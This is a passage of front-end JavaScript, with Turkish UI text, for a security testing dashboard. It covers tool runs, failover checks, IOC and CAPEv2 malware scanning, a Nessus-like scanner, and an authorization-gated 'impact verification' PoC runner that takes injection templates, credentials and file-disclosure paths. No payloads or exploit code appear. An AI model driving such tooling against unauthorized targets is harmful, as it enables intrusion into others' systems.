  clog('vuln',`Derin sonda ${d.check}: ${d.status}${d.verified!==undefined?' verified='+d.verified:''}`,d.status==='done'?'success':'info');
}
function handleDeepComplete(d){
  if(!d||d.task_id!==currentDeepTask) return;
  renderJson('deep-results',d); resetDeep();
}
function handleDeepCancelled(d){
  if(!d||d.task_id!==currentDeepTask) return;
  renderJson('deep-results',{status:'cancelled',task_id:d.task_id}); resetDeep();
}

window.runSecurityTool=async function(){
  if(currentToolTask){ clog('vuln','Araç zaten çalışıyor','warn'); return; }
  const tool=$('tool-name')?.value;
  const target=$('tool-target')?.value?.trim();
  if(!target){ alert('Hedef girin'); return; }
  btn('tool-btn',true); stopBtn('tool-stop-btn',false);
  renderJson('tool-results',{status:'starting',tool,target});
  const data=await api('/api/tools/run',{method:'POST',body:{tool,target}});
  if(data?.task_id){
    currentToolTask=data.task_id; activeTasks[data.task_id]={tool:'security_tool',target}; refreshTaskCount();
    pollTool(data.task_id);
  } else { renderJson('tool-results',data); btn('tool-btn',false); stopBtn('tool-stop-btn',true); }
};

async function pollTool(id){
  const iv=setInterval(async()=>{
    const d=await api('/api/tools/status/'+id);
    if(!d||d.status==='error'){ clearInterval(iv); renderJson('tool-results',d||{error:'not_found'}); resetTool(); return; }
    if(d.status==='completed'||d.status==='cancelled'||d.status==='error'){
      clearInterval(iv); renderJson('tool-results',d); resetTool();
    }
  },1000);
}

function resetTool(){ currentToolTask=null; btn('tool-btn',false); stopBtn('tool-stop-btn',true); }

window.stopSecurityTool=async function(){
  if(!currentToolTask) return;
  await api('/api/tools/cancel/'+currentToolTask,{method:'POST'});
  clog('vuln','Araç iptal edildi','warn');
};

function handleToolComplete(d){
  if(!d||d.task_id!==currentToolTask) return;
  renderJson('tool-results',d); resetTool();
}
function handleToolCancelled(d){
  if(!d||d.task_id!==currentToolTask) return;
  renderJson('tool-results',{status:'cancelled',task_id:d.task_id}); resetTool();
}

// Panel açıldığında durumları tazele
const vulnTab=document.querySelector('[data-tab="vulnerability"]');
if(vulnTab) vulnTab.addEventListener('click',()=>{ window.loadAdvancedStatus(); window.loadVulnVerifications?.(); });

document.addEventListener('DOMContentLoaded',()=>{ setTimeout(()=>window.loadAdvancedStatus?.(),400); });
document.addEventListener('DOMContentLoaded',init);

// ── DR / RESILIENCE ────────────────────────────────────────────────────────────
let currentDrTask=null;

window.drHealth=async function(){
  const target=$('dr-health-target')?.value?.trim();
  const port=parseInt($('dr-health-port')?.value||'4567',10);
  if(!target){ alert('Hedef girin'); return; }
  renderJson('dr-health-result',{status:'checking',target,port});
  renderJson('dr-health-result',await api('/api/dr/health',{method:'POST',body:{target,port,path:'/',timeout:2}}));
};

window.drVerifyBackup=async function(){
  const source=$('dr-src')?.value?.trim();
  const backup=$('dr-bak')?.value?.trim();
  if(!source||!backup){ alert('Kaynak ve yedek yollarını girin'); return; }
  renderJson('dr-backup-result',await api('/api/dr/backup/verify',{method:'POST',body:{source,backup}}));
};

function drBusy(buttonId,stopId){
  btn(buttonId,true); stopBtn(stopId,false);
  currentDrTask='pending';
}
function drIdle(){ currentDrTask=null; btn('dr-failover-btn',false); stopBtn('dr-stop-btn',true); btn('dr-detect-btn',false); stopBtn('dr-detect-stop-btn',true); }

async function pollDr(resultId){
  const id=currentDrTask;
  const iv=setInterval(async()=>{
    const d=await api('/api/dr/status/'+id);
    if(!d||d.status==='error'){ clearInterval(iv); renderJson(resultId,d||{error:'not_found'}); drIdle(); return; }
    if(d.status==='completed'||d.status==='cancelled'){
      clearInterval(iv); renderJson(resultId,d); drIdle();
    }
  },800);
}

window.drFailover=async function(){
  if(currentDrTask){ clog('dr','DR ölçümü zaten çalışıyor','warn'); return; }
  const ph=$('dr-primary')?.value?.trim(), pp=parseInt($('dr-primary-port')?.value||'80',10);
  const bh=$('dr-backup')?.value?.trim(), bp=parseInt($('dr-backup-port')?.value||'80',10);
  if(!ph||!bh){ alert('Birincil ve yedek host girin'); return; }
  drBusy('dr-failover-btn','dr-stop-btn');
  renderJson('dr-result',{status:'starting',primary:ph,backup:bh});
  const d=await api('/api/dr/failover',{method:'POST',body:{
    primary:{host:ph,port:pp,path:'/'}, backup:{host:bh,port:bp,path:'/'},
    duration:parseInt($('dr-duration')?.value||'30',10), interval:1
  }});
  if(d?.task_id){ currentDrTask=d.task_id; activeTasks[d.task_id]={tool:'dr_failover',target:ph}; refreshTaskCount(); pollDr('dr-result'); }
  else { renderJson('dr-result',d); drIdle(); }
};

window.drDetection=async function(){
  if(currentDrTask){ clog('dr','DR ölçümü zaten çalışıyor','warn'); return; }
  const target=$('dr-detect-target')?.value?.trim();
  const check=$('dr-detect-check')?.value?.trim();
  if(!target){ alert('Hedef girin'); return; }
  drBusy('dr-detect-btn','dr-detect-stop-btn');
  renderJson('dr-detect-result',{status:'starting',target,check_url:check});
  const d=await api('/api/dr/detection',{method:'POST',body:{target,port:4567,path:'/',check_url:check,duration:20,interval:1}});
  if(d?.task_id){ currentDrTask=d.task_id; activeTasks[d.task_id]={tool:'dr_detection',target}; refreshTaskCount(); pollDr('dr-detect-result'); }
  else { renderJson('dr-detect-result',d); drIdle(); }
};

window.drCancel=async function(){
  if(!currentDrTask||currentDrTask==='pending') return;
  await api('/api/dr/cancel/'+currentDrTask,{method:'POST'});
  clog('dr','DR ölçümü iptal edildi','warn');
};

function handleDrEvent(d){
  if(!d||d.task_id!==currentDrTask) return;
  if(d.type==='sample') return;
  clog('dr',`${d.type}: ${d.at||''}`,d.type==='primary_down'?'warn':'info');
}
function handleDrComplete(d){
  if(!d||d.task_id!==currentDrTask) return;
  renderJson(d.type==='detection'?'dr-detect-result':'dr-result',d); drIdle();
}
function handleDrCancelled(d){
  if(!d||d.task_id!==currentDrTask) return;
  clog('dr','DR ölçümü iptal edildi','warn'); drIdle();
}

// ── MALWARE / IOC (salt okunur, gerçek eşleştirme) ────────────────────────────
let currentMalwareTask=null;

window.loadMalwareStatus=async function(){
  try{
    const d=await api('/api/malware/status')||{};
    renderJson('malware-status',{
      available:d.available, feed_path:d.feed_path, counts:d.counts,
      note:d.note, simulated:d.simulated
    });
  }catch(e){ renderJson('malware-status',{error:e.message}); }
};

window.startMalwareScan=async function(){
  if(currentMalwareTask){ clog('malware','IOC taraması zaten çalışıyor','warn'); return; }
  const paths=($('malware-paths')?.value||'').split(/\r?\n/).map(s=>s.trim()).filter(Boolean);
  btn('malware-btn',true); stopBtn('malware-stop-btn',false);
  setHTML('malware-results','<span class="sp"></span> IOC beslemesi okunuyor...');
  const d=await api('/api/malware/scan',{method:'POST',body:{paths}});
  if(d?.task_id){
    currentMalwareTask=d.task_id;
    activeTasks[d.task_id]={tool:'malware',target:'127.0.0.1'};
    pollMalware(d.task_id);
    clog('malware',`IOC taraması başladı (${paths.length} yol)`,'info');
  }else{
    btn('malware-btn',false); stopBtn('malware-stop-btn',true);
    setHTML('malware-results',`<span style="color:var(--r)">Tarama başlatılamadı: ${esc(d?.error||'bilinmeyen hata')}</span>`);
    clog('malware',`IOC taraması başlatılamadı: ${d?.error||'bilinmeyen hata'}`,'err');
  }
};

window.stopMalwareScan=async function(){
  if(!currentMalwareTask){ clog('malware','Aktif IOC taraması yok','warn'); return; }
  const d=await api('/api/malware/cancel/'+encodeURIComponent(currentMalwareTask),{method:'POST'});
  if(d?.status==='cancelled'||d?.status==='not_running'){
    setHTML('malware-results','⏹ IOC taraması durduruluyor...');
    clog('malware','⏹ IOC taraması durduruluyor','warn');
  }
};

function pollMalware(taskId){
  const iv=setInterval(async()=>{
    const st=await api('/api/malware/status/'+encodeURIComponent(taskId));
    if(!st) return;
    if(['completed','cancelled','error'].includes(st.status)){
      clearInterval(iv);
      if(st.status==='cancelled') handleMalwareCancelled(st);
      else handleMalwareComplete(st);
      if(currentMalwareTask===taskId) currentMalwareTask=null;
      delete activeTasks[taskId]; refreshTaskCount();
    }
  },1000);
}

function handleMalwareProgress(data){
  if(currentMalwareTask && data.task_id && data.task_id!==currentMalwareTask) return;
  if(data.stage) setHTML('malware-results',`Aşama: ${esc(data.stage)}`);
}

function handleMalwareComplete(data){
  btn('malware-btn',false); stopBtn('malware-stop-btn',true);
  if(currentMalwareTask===data.task_id) currentMalwareTask=null;
  renderJson('malware-results',data);
  const count=Array.isArray(data.findings)?data.findings.length:0;
  clog('malware',`IOC taraması bitti: ${count} eşleşme, verified=${data.verified===true}`,count?'warn':'ok');
}

function handleMalwareCancelled(data){
  btn('malware-btn',false); stopBtn('malware-stop-btn',true);
  if(currentMalwareTask===data.task_id) currentMalwareTask=null;
  setHTML('malware-results','⏹ IOC taraması durduruldu');
  clog('malware','⏹ IOC taraması durduruldu','warn');
}

// ── IOC İTİBAR SORGUSU (Prompt 3 — aynı MalwareIocScanner.query_indicator) ─────
window.queryMalwareIoc = async function(){
  const raw=($('malware-query-indicator')?.value||'').trim();
  if(!raw){ setHTML('malware-query-result','Gösterge (hash / alan adı / IP / URL) gerekli.'); return; }
  const kind=$('malware-query-kind')?.value||'';
  const online=$('malware-query-online')?.checked===true;
  btn('malware-query-btn',true);
  setHTML('malware-query-result','<span class="sp"></span> IOC itibarı sorgulanıyor...');
  const body={indicator:raw,online};
  if(kind) body.kind=kind;
  const d=await api('/api/malware/query',{method:'POST',body});
  btn('malware-query-btn',false);
  renderJson('malware-query-result',d||{error:'no_response'});
  const r=Array.isArray(d?.results)?d.results[0]:null;
  if(r?.malicious===true) clog('malware',`IOC eşleşmesi: ${r.indicator} (${(r.sources||[]).join(', ')})`,'warn');
  else clog('malware',`IOC eşleşmesi yok: ${raw} — confidence: ${r?.confidence||'unknown'} (temiz hükmü değil)`,'info');
};

window.loadMalwareReputation = async function(){
  const d=await api('/api/malware/reputation');
  renderJson('malware-query-result',d||{error:'no_response'});
};

// ── CAPEv2 DİNAMİK ANALİZ (izole sandbox; fail-closed) ────────────────────────
let currentCapeTask=null;

window.loadCapeStatus = async function(){
  try{
    const d=await api('/api/cape/status')||{};
    renderJson('cape-status',{
      status:d.status, configured:d.configured, url:d.url,
      api_key_configured:d.api_key_configured, persistence:d.persistence,
      sqlite_available:d.sqlite_available, persisted_count:d.persisted_count,
      note:d.note, simulated:d.simulated
    });
  }catch(e){ renderJson('cape-status',{error:e.message}); }
};

window.loadCapeTasks = async function(){
  const d=await api('/api/cape/tasks');
  renderJson('cape-result',d||{error:'no_response'});
};

function renderCapeTimeline(events){
  const el=$('cape-timeline'); if(!el) return;
  const list=Array.isArray(events)?events:[];
  if(!list.length){ el.innerHTML='<span class="dim">Zaman çizelgesi olayı yok.</span>'; return; }
  el.innerHTML='<div style="font-weight:600;margin-bottom:6px">Zaman Çizelgesi ('+list.length+' olay)</div>'+list.map(e=>
    `<div style="margin-bottom:4px"><span class="dim">${esc(e.at||'')}</span> [${esc(e.type||'')}] <b>${esc(e.title||'')}</b> <span class="dim">${esc(e.detail||'')}</span></div>`
  ).join('');
}

function renderCapeResult(d){
  renderJson('cape-result',d);
  if(d&&Array.isArray(d.timeline)) renderCapeTimeline(d.timeline);
}

window.startCapeAnalysis = async function(){
  if(currentCapeTask){ clog('malware','CAPE analizi zaten çalışıyor','warn'); return; }
  const path=($('cape-path')?.value||'').trim();
  if(!path){ setHTML('cape-result','Dosya yolu gerekli.'); return; }
  const consent=$('cape-consent')?.checked===true;
  const authorized=$('cape-authorized')?.checked===true;
  const query_ioc=$('cape-query-ioc')?.checked===true;
  btn('cape-btn',true); stopBtn('cape-stop-btn',false);
  setHTML('cape-result','<span class="sp"></span> CAPEv2 analizi için gönderiliyor...');
  renderCapeTimeline([]);
  const d=await api('/api/cape/submit',{method:'POST',body:{path,consent,authorized,query_ioc}});
  if(d?.task_id && d?.status==='started'){
    currentCapeTask=d.task_id;
    activeTasks[d.task_id]={tool:'cape',target:'127.0.0.1'};
    clog('malware',`CAPEv2 analizi başladı: ${d.task_id}`,'info');
    pollCape(d.task_id);
  } else {
    btn('cape-btn',false); stopBtn('cape-stop-btn',true);
    renderJson('cape-result',d||{error:'no_response'});
    clog('malware',`CAPEv2 analizi başlatılamadı: ${d?.reason||d?.error||'bilinmeyen'}`,'err');
  }
};

function pollCape(taskId){
  const iv=setInterval(async()=>{
    const st=await api('/api/cape/tasks/'+encodeURIComponent(taskId));
    if(!st) return;
    if(['completed','cancelled','error','unavailable','timeout'].includes(st.status)){
      clearInterval(iv);
      if(currentCapeTask===taskId) currentCapeTask=null;
      btn('cape-btn',false); stopBtn('cape-stop-btn',true);
      delete activeTasks[taskId]; refreshTaskCount();
      renderCapeResult(st);
      if(st.status==='completed') clog('malware',`CAPEv2 analizi tamamlandı: ${st.cape_task_id||st.task_id}`,'warn');
      else if(st.status==='cancelled') clog('malware','CAPEv2 analizi iptal edildi','warn');
      else clog('malware',`CAPEv2 analizi hatası: ${st.reason||st.error||st.status}`,'err');
    }
  },1000);
}

window.stopCapeAnalysis = async function(){
  if(!currentCapeTask){ clog('malware','Aktif CAPE analizi yok','warn'); return; }
  const d=await api('/api/cape/cancel/'+encodeURIComponent(currentCapeTask),{method:'POST'});
  if(d?.status==='cancelling'||d?.status==='not_running') clog('malware','CAPEv2 analizi iptal ediliyor','warn');
};

// ── IMPACT VERIFICATION (açık onay + gerçek PoC) ───────────────────────────────
let impactToken=null, currentImpactTask=null;
const IMPACT_ACKS=['written_authorization','scope_confirmed','no_destruction','liability_accepted'];

window.loadImpactNotice=async function(){
  const n=await api('/api/impact/notice');
  const el=$('impact-notice-text');
  if(el) el.textContent=n?.text||'Uyarı yüklenemedi.';
  if(n?.acknowledgments){
    n.acknowledgments.forEach(a=>{
      const label=document.querySelector(`label:has(#impact-ack-${a.id})`);
      if(label) label.textContent=' '+a.label;
    });
  }
};

window.impactToggleFields=function(){
  const t=$('impact-poc-type')?.value||'marker_reflection';
  const show=(id,on)=>{ const el=$(id); if(el) el.style.display=on?'flex':'none'; };
  show('impact-fields-marker',t==='marker_reflection');
  show('impact-field-cleanup',t==='marker_reflection');
  show('impact-fields-basic',t==='http_basic');
  show('impact-fields-file',t==='file_disclosure');
};

window.impactToggleAnonymous=function(){
  const anon=$('impact-anonymous')?.checked===true;
  const op=$('impact-operator');
  if(op){ op.disabled=anon; if(anon) op.value='ANONYMOUS'; }
};

window.impactAuthorize=async function(){
  const anon=$('impact-anonymous')?.checked===true;
  const payload={
    operator:anon?'ANONYMOUS':($('impact-operator')?.value?.trim()||''),
    anonymous:anon,
    targets:($('impact-targets')?.value||'').split(/[\s,;]+/).map(s=>s.trim()).filter(Boolean)
  };
  IMPACT_ACKS.forEach(id=>{ payload[id]=$(`impact-ack-${id}`)?.checked===true; });
  const d=await api('/api/impact/authorize',{method:'POST',body:payload});
  renderJson('impact-auth-status',d);
  if(d?.accepted){
    impactToken=d.token;
    clog('impact',`Onay alındı: ${d.operator} (${d.audit_written?'kayıtlı':'KAYIT YOK'})`,d.audit_written?'ok':'warn');
  } else {
    impactToken=null;
    clog('impact',`Onay reddedildi: ${d?.reason||'bilinmeyen neden'}`,'err');
  }
};

window.impactStatus=async function(){
  const d=await api('/api/impact/status?token='+encodeURIComponent(impactToken||''));
  renderJson('impact-auth-status',d);
  if(d?.valid===false && impactToken){ impactToken=null; clog('impact','Onay süresi bitti veya geçersiz; yeniden onay gerekir','warn'); }
};

window.impactPrintDocument=async function(){
  const notice=await api('/api/impact/notice')||{};
  const state=await api('/api/impact/status?token='+encodeURIComponent(impactToken||''))||{};
  const anon=$('impact-anonymous')?.checked===true;
  const operator=anon?'ANONYMOUS':($('impact-operator')?.value?.trim()||state.operator||'-');
  const targets=($('impact-targets')?.value||'').split(/[\s,;]+/).map(s=>s.trim()).filter(Boolean);
  const checks=IMPACT_ACKS.map(id=>`<li>${esc((notice.acknowledgments||[]).find(a=>a.id===id)?.label||id)}: <b>${$(`impact-ack-${id}`)?.checked?'ONAYLANDI':'ONAYLANMADI'}</b></li>`).join('');
  const token=impactToken||'-';
  const printState=state.valid?'ONAYLANMIŞ':'ONAY BEKLİYOR / GEÇERSİZ';
  const html=`<!doctype html><html lang="tr"><head><meta charset="utf-8"><title>Etki Doğrulama Onay Belgesi</title>
<style>body{font-family:Segoe UI,Arial,sans-serif;color:#111;margin:32px;line-height:1.5}h1{color:#a11;font-size:20px}pre{white-space:pre-wrap;background:#f6f6f6;padding:12px;border:1px solid #ccc}table{border-collapse:collapse;width:100%;margin:14px 0}td,th{border:1px solid #bbb;padding:7px;text-align:left;font-size:13px}th{background:#eee}.stamp{font-weight:bold;color:#a11}@media print{body{margin:12mm}}</style></head><body>
<h1>YASAL UYARI — ETKİ DOĞRULAMA ONAY BELGESİ</h1>
<p class="stamp">Durum: ${esc(printState)}</p>
<pre>${esc(notice.text||'Uyarı yüklenemedi.')}</pre>
<h2>Onay Kaydı</h2>
<table>
<tr><th>Alan</th><th>Değer</th></tr>
<tr><td>Onaylayan</td><td>${esc(operator)}</td></tr>
<tr><td>Anonim onay</td><td>${anon?'EVET':'HAYIR'}</td></tr>
<tr><td>Hedefler</td><td>${esc(targets.join(', ')||'-')}</td></tr>
<tr><td>Token</td><td>${esc(token)}</td></tr>
<tr><td>Geçerlilik</td><td>${esc(state.expires_at||'-')}</td></tr>
<tr><td>Uyarı SHA256</td><td>${esc(notice.notice_sha256||state.notice_sha256||'-')}</td></tr>
<tr><td>Denetim dosyası</td><td>${esc(state.audit_file||'log/impact_authorization.jsonl')}</td></tr>
<tr><td>Yazdırma zamanı</td><td>${esc(new Date().toISOString())}</td></tr>
</table>
<h2>Beyanlar</h2><ol>${checks}</ol>
<p>Bu belge, gerçek PoC çalıştırmalarının sorumluluk ve yetki kanıtıdır. Malware, yıkıcı kalıcı kod, veri silme veya servis çökertme içermez.</p>
</body></html>`;
  const win=window.open('','_blank');
  if(!win){ alert('Yazdırma penceresi açılamadı; popup engelini kaldırın.'); return; }
  win.document.open(); win.document.write(html); win.document.close();
  setTimeout(()=>{ try{ win.focus(); win.print(); }catch(e){} },250);
};

window.impactStart=async function(){
  if(!impactToken){ alert('Önce yasal uyarıyı okuyup onay belgesini imzalayın.'); return; }
  if(currentImpactTask){ clog('impact','PoC zaten çalışıyor','warn'); return; }
  const poc_type=$('impact-poc-type')?.value||'marker_reflection';
  let params={};
  try { params=JSON.parse($('impact-params')?.value||'{}'); }
  catch(e){ alert('Parametreler geçerli JSON değil.'); return; }
  if(!params||typeof params!=='object'||Array.isArray(params)){ alert('Parametreler JSON nesnesi olmalı.'); return; }

  const payload={
    token:impactToken,
    target:$('impact-target')?.value?.trim(),
    port:parseInt($('impact-port')?.value||'80',10),
    ssl:$('impact-ssl')?.checked===true,
    path:$('impact-path')?.value?.trim()||'/',
    method:$('impact-method')?.value||'GET',
    poc_type, params,
    inject_param:$('impact-inject-param')?.value?.trim(),
    template:$('impact-template')?.value,
    cleanup_template:$('impact-cleanup-template')?.value,
    username:$('impact-username')?.value,
    password:$('impact-password')?.value,
    file_path:$('impact-file-path')?.value?.trim(),
    expected_sha256:$('impact-expected-sha256')?.value?.trim()
  };
  btn('impact-start-btn',true); stopBtn('impact-stop-btn',false);
  renderJson('impact-result',{status:'starting',target:payload.target,poc_type,simulated:false});
  const d=await api('/api/impact/run',{method:'POST',body:payload});
  if(d?.task_id){
    currentImpactTask=d.task_id;
    activeTasks[d.task_id]={tool:'impact_poc',target:payload.target}; refreshTaskCount();
    pollImpact(d.task_id);
  } else {
    renderJson('impact-result',d||{error:'api_unavailable'});
    impactIdle();
  }
};

async function pollImpact(id){
  const iv=setInterval(async()=>{
    const d=await api('/api/impact/status/'+id);
    if(!d||d.status==='error'){ clearInterval(iv); renderJson('impact-result',d||{error:'not_found'}); impactIdle(); return; }
    if(['completed','cancelled','error'].includes(d.status)){
      clearInterval(iv); renderJson('impact-result',d); impactIdle();
    }
  },800);
}

function impactIdle(){
  currentImpactTask=null;
  btn('impact-start-btn',false); stopBtn('impact-stop-btn',true);
}

window.impactCancel=async function(){
  if(!currentImpactTask) return;
  await api('/api/impact/cancel/'+currentImpactTask,{method:'POST'});
  clog('impact','PoC iptali istendi','warn');
};

function handleImpactProgress(d){
  if(!d||d.task_id!==currentImpactTask) return;
  clog('impact',`${d.stage||'adım'}: ${d.detail||''}`,'info');
}
function handleImpactComplete(d){
  if(!d||d.task_id!==currentImpactTask) return;
  renderJson('impact-result',d);
  clog('impact',`PoC tamamlandı — verified=${!!d.verified}, simulated=${!!d.simulated}`,d.verified?'ok':'warn');
  impactIdle();
}
function handleImpactCancelled(d){
  if(!d||d.task_id!==currentImpactTask) return;
  renderJson('impact-result',{status:'cancelled',task_id:d.task_id,verified:false,simulated:false});
  clog('impact','PoC iptal edildi','warn');
  impactIdle();
}

const impactTab=document.querySelector('[data-tab="impact"]');
if(impactTab) impactTab.addEventListener('click',()=>window.loadImpactNotice?.());
document.addEventListener('DOMContentLoaded',()=>{ setTimeout(()=>{ window.loadImpactNotice?.(); window.impactToggleFields?.(); window.impactToggleAnonymous?.(); },450); });

const malwareTab=document.querySelector('[data-tab="malware"]');
if(malwareTab) malwareTab.addEventListener('click',()=>{ window.loadMalwareStatus?.(); window.loadCapeStatus?.(); });
document.addEventListener('DOMContentLoaded',()=>{
  setTimeout(()=>{
    window.loadNmapToolStatus?.();
    window.loadMalwareStatus?.();
    window.loadCapeStatus?.();
    window.updateNmapTechnique?.();
    window.updateFloodType?.();
    window.loadNessusStatus?.();
    window.loadAssets?.();
    window.loadFindings?.();
    window.loadComplianceStatus?.();
  },500);
});

// ── NESSUS-LIKE YEREL ORKESTRATÖR (API / BINARY YOK) ─────────────────────────
let currentNessusTask=null;
let nessusTemplates=[];
let localComplianceTargets=['127.0.0.1','::1','localhost'];
let lastNessusTemplateId=null;

window.loadNessusStatus = async function() {
  const [d,c,cred] = await Promise.all([
    api('/api/nessus/status'),
    api('/api/compliance/status'),
    api('/api/credentialed/status')
  ]);
  if(!d) { setText('nessus-engine-status','API unavailable'); return; }
  if(c && Array.isArray(c.local_targets) && c.local_targets.length) {
    localComplianceTargets = c.local_targets.map(x=>String(x).toLowerCase());
  }
  const engineStatus = Object.assign({}, d.engines || d);
  if(cred && cred.credentialed) {
    engineStatus.credentialed = Object.assign({}, engineStatus.credentialed || {}, {
      ssh_available: cred.ssh_available,
      vault: cred.vault,
      patch_feed: cred.patch_feed
    });
  }
  renderJson('nessus-engine-status', engineStatus);
  nessusTemplates = Array.isArray(d.templates) ? d.templates : [];
  const sel = $('nessus-template');
  if(sel) {
    const prev = sel.value;
    sel.innerHTML = nessusTemplates.map(t=>
      `<option value="${esc(t.id)}">${esc(t.name)}${t.status==='ready'?'':' (hazır değil)'}</option>`
    ).join('');
    if([...sel.options].some(o=>o.value===prev)) sel.value=prev;
  }
  window.updateNessusTemplateInfo?.();
};

window.updateNessusTemplateInfo = function() {
  const id = $('nessus-template')?.value || 'basic_network';
  const t = nessusTemplates.find(x=>x.id===id);
  const el = $('nessus-template-info');
  if(!el) return;
  if(!t) { el.textContent='Şablon seçilmedi.'; return; }
  el.textContent = `${t.description||''}\nDurum: ${t.status||'unknown'}${t.reason?` (${t.reason})`:''}\nMotorlar: ${(t.engines||[]).join(', ')}`;
  if(id==='policy_compliance') {
    el.textContent += '\nUYARI: Bu şablon yalnızca BU MAKİNEYİ denetler. Modem/switch/firewall gibi ağ cihazları için Basic Network Scan veya Web App Test kullanın.';
    const targetInput=$('nessus-target');
    const currentTarget=targetInput?.value?.trim()||'';
    if(currentTarget && !localComplianceTargets.includes(currentTarget.toLowerCase())) {
      targetInput.value='127.0.0.1';
      clog('nessus',`Policy Compliance hedefi bu makine olarak ayarlandı (${currentTarget} → 127.0.0.1)`,'warn');
    }
  }
  if(id==='local_sweep') {
    el.textContent += '\nBu tarama modeme değil modeme bağlı cihazlara bakar. Hedef olarak yerel bir IP (örn. 172.29.0.5) veya yerel CIDR (örn. 192.168.1.0/24) verin; bulunduğu yerel ağ otomatik taranır.';
    const targetInput=$('nessus-target');
    if(targetInput) targetInput.placeholder='192.168.1.0/24 veya 172.29.0.5';
  }
  const changed = lastNessusTemplateId !== id;
  lastNessusTemplateId = id;
  const portsInput=$('nessus-ports');
  if(portsInput) {
    if(id==='policy_compliance') {
      portsInput.value=''; portsInput.disabled=true;
    } else {
      portsInput.disabled=false;
      const current=portsInput.value?.trim()||'';
      if(changed || !current) {
        portsInput.value = id==='web_app' ? '80,443' : (t.default_ports || '1-1000');
      } else if(id==='web_app') {
        const hasWebPort=/(?:^|[,\s])(?:80|443|8080|8443|9443)(?:$|[,\s])/.test(current);
        if(!hasWebPort) portsInput.value='80,443';
      }
    }
  }
  const start = $('nessus-start-btn');
  if(start) start.title = t.status==='ready' ? 'Gerçek motorlarla çalıştır' : 'Bu şablon henüz implemente edilmedi';
};

window.startNessusScan = async function() {
  if(currentNessusTask) {
    const old=await api('/api/nessus/status/'+encodeURIComponent(currentNessusTask));
    if(old && old.status && old.status!=='running') {
      nessusIdle();
      clog('nessus','Önceki tarama zaten bitmiş; durum sıfırlandı','warn');
    } else if(old && old.status==='running') {
      clog('nessus','Aktif yerel tarama var; önce Stop veya tamamlanmasını bekleyin','warn');
      return;
    }
  }
  let target = $('nessus-target')?.value?.trim() || '';
  const template = $('nessus-template')?.value || 'basic_network';
  if(!target) { alert('Hedef gerekli'); return; }
  if(template==='policy_compliance' && !localComplianceTargets.includes(target.toLowerCase())) {
    alert('Policy Compliance yalnızca bu makineyi denetler ("'+target+'") bir ağ cihazıysa Basic Network Scan kullanın. Hedef 127.0.0.1 olarak değiştirildi.');
    target='127.0.0.1';
    const targetInput=$('nessus-target'); if(targetInput) targetInput.value=target;
  }
  const t = nessusTemplates.find(x=>x.id===template);
  if(t && t.status !== 'ready') {
    alert('Bu şablon henüz gerçek motorlara bağlanmadı: ' + (t.reason||t.status));
    return;
  }
  let portsValue = $('nessus-ports')?.value?.trim() || '';
  if(template==='web_app') {
    const hasWebPort=/(?:^|[,\s])(?:80|443|8080|8443|9443)(?:$|[,\s])/.test(portsValue);
    if(!hasWebPort) {
      portsValue='80,443';
      const p=$('nessus-ports'); if(p) p.value=portsValue;
      clog('nessus','Web App Test için portlar 80,443 olarak ayarlandı','warn');
    }
  } else if(!portsValue && template!=='policy_compliance') {
    portsValue='1-1000';
  }
  btn('nessus-start-btn',true); stopBtn('nessus-stop-btn',false);
  setText('nessus-stage','queued'); setProgress('nessus-progress',2);
  setHTML('nessus-results','<div style="padding:24px;text-align:center;color:var(--td)"><span class="sp"></span> Yerel orkestratör başlatılıyor...</div>');
  setText('nessus-steps','--');

  const d = await api('/api/nessus/scan',{method:'POST',body:{
    target, template,
    ports: portsValue,
    timeout: parseInt($('nessus-timeout')?.value||180)
  }});
  if(!d?.task_id) {
    nessusIdle();
    setText('nessus-stage', d?.error==='target_out_of_scope' ? 'denied' :
      (d?.error==='remote_credentialed_not_implemented' ? 'denied' : 'error'));
    setProgress('nessus-progress',0);
    renderJson('nessus-results', d||{error:'api_unavailable'});
    clog('nessus',`Tarama başlatılamadı: ${d?.error||'api_unavailable'}`,'err');
    return;
  }
  currentNessusTask = d.task_id;
  activeTasks[d.task_id] = {tool:'nessus',target,template}; refreshTaskCount();
  clog('nessus',`Yerel tarama başladı: ${target} | şablon: ${template}`,'info');
  pollNessus(d.task_id);
};

function pollNessus(id) {
  const iv = setInterval(async()=>{
    const d = await api('/api/nessus/status/'+encodeURIComponent(id));
    if(!d) return;
    const lines = (d.steps||[]).map(s=>`${s.at||''} ${s.stage||''} ${s.status||''} ${s.detail||''}`).join('\n');
    if(lines) setText('nessus-steps',lines);
    if(d.status==='running') {
      const last = (d.steps||[]).slice(-1)[0];
      if(last) setText('nessus-stage',`${last.stage}: ${last.status}`);
      return;
    }
    clearInterval(iv);
    renderJson('nessus-results',d);
    nessusIdle();
  },1000);
}

function nessusIdle() {
  currentNessusTask=null;
  btn('nessus-start-btn',false); stopBtn('nessus-stop-btn',true);
}

window.stopNessusScan = async function() {
  if(!currentNessusTask) { clog('nessus','Aktif yerel tarama yok','warn'); return; }
  await api('/api/nessus/cancel/'+encodeURIComponent(currentNessusTask),{method:'POST'});
  clog('nessus','Yerel tarama iptali istendi','warn');
};

function handleNessusStep(d) {
  if(!d || d.task_id!==currentNessusTask) return;
  setText('nessus-stage',`${d.stage||'adım'}: ${d.status||''}`);
  const el=$('nessus-steps');
  if(el) el.textContent=(el.textContent==='--'?'':el.textContent+'\n')+`${d.at||''} ${d.stage||''} ${d.status||''} ${d.detail||''}`;
  clog('nessus',`${d.stage||'adım'}: ${d.detail||''}`,'info');
}
function handleNessusProgress(d) {
  if(!d || d.task_id!==currentNessusTask) return;
  if(d.progress!=null) setProgress('nessus-progress',d.progress);
}
function handleNessusComplete(d) {
  if(!d || d.task_id!==currentNessusTask) return;
  setProgress('nessus-progress',100);
  renderJson('nessus-results',d);
  clog('nessus',`Yerel tarama tamamlandı — ${(d.findings||[]).length} gerçek bulgu, kaynak=${d.discovery?.source||'unknown'}`,'ok');
  nessusIdle();
}
function handleNessusCancelled(d) {
  if(!d || d.task_id!==currentNessusTask) return;
  renderJson('nessus-results',{status:'cancelled',task_id:d.task_id,simulated:false});
  clog('nessus','Yerel tarama iptal edildi','warn');
  nessusIdle();
}
function handleNessusError(d) {
  if(!d || d.task_id!==currentNessusTask) return;
  renderJson('nessus-results',d);
  clog('nessus',`Yerel tarama hatası: ${d.error||'unknown'}`,'err');
  nessusIdle();
}

const nessusTab=document.querySelector('[data-tab="nessus"]');
if(nessusTab) nessusTab.addEventListener('click',()=>window.loadNessusStatus?.());

// ── YETKİLİ HEDEF + KİMLİK YÖNETİMİ ──────────────────────────────────────────
let currentAuthzTask=null;
let authzPollTimer=null;

window.loadAuthz = async function() {
  const [scope, profiles, audit] = await Promise.all([
